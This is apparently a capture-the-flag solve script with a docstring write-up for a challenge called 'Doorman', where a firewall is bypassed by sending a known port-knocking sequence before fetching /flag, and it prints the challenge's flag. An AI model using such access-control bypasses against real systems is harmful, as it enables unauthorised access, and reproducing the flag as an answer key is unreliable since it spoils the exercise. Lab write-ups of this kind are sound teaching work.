r"""
Doorman -- defeat a port-knocking firewall to reach a blocked /flag.

    "The flag is served at /flag, but the firewall blocks it: a direct
     request is refused (HTTP 403, 'DROP'). The firewall uses port knocking:
     it opens /flag for your address only after it sees you 'knock' on a
     specific sequence of ports, in order, within a time limit. Here the
     knock is an HTTP request to /knock/<port>."

FLAG: cns{knock_knock_who_is_allowed}

===================================================================
Finding the service
===================================================================
The challenge gives the bare host http://cns-test.idlab.uantwerpen.be, but
plain HTTP there 301-redirects everything to HTTPS, which serves the CTFd
platform (so /knock and /flag 404). Each challenge actually listens on its
own port -- a quick scan of the challenge range finds the one whose /flag
answers with the firewall's "DROP" page:

    http://cns-test.idlab.uantwerpen.be:50023/flag  -> 403 "DROP ... closed"

That is Doorman.

===================================================================
The knock (from the given knockd.conf)
===================================================================
    [openflag]
        sequence    = 9001,9002,9003
        seq_timeout = 10          # all knocks within 10 s
        cmd_timeout = 10          # /flag stays open 10 s after the knock

So: GET /knock/9001, /knock/9002, /knock/9003 in order (each returns
{"status":"knock received"}), then GET /flag within the window -- it flips
from "DROP" to "ACCEPT: cns{...}". Doing it all in one quick burst stays well
inside both 10-second timers.

Pure standard library. Run:  python3 solve.py
(Override with:  python3 solve.py <base_url_with_port>)
"""
import sys
import re
import urllib.request

BASE = "http://cns-test.idlab.uantwerpen.be:50023"
SEQUENCE = [9001, 9002, 9003]


def get(url):
    with urllib.request.urlopen(url, timeout=15) as r:
        return r.read().decode(errors="replace")


def main():
    base = (sys.argv[1] if len(sys.argv) > 1 else BASE).rstrip("/")
    print(f"[*] Target {base}")

    try:
        print("[*] /flag before knock:", get(base + "/flag").strip())
    except Exception as exc:          # a 403 raises; show its body
        print("[*] /flag before knock refused:", exc)

    for port in SEQUENCE:
        print(f"[*] knock {port}:", get(f"{base}/knock/{port}").strip())

    body = get(base + "/flag")
    print("[*] /flag after knock:", body.strip())
    m = re.search(r"cns\{[^}]*\}", body)
    print("\n[+] Flag:", m.group() if m else "(not found -- window may have closed, retry)")


if __name__ == "__main__":
    main()
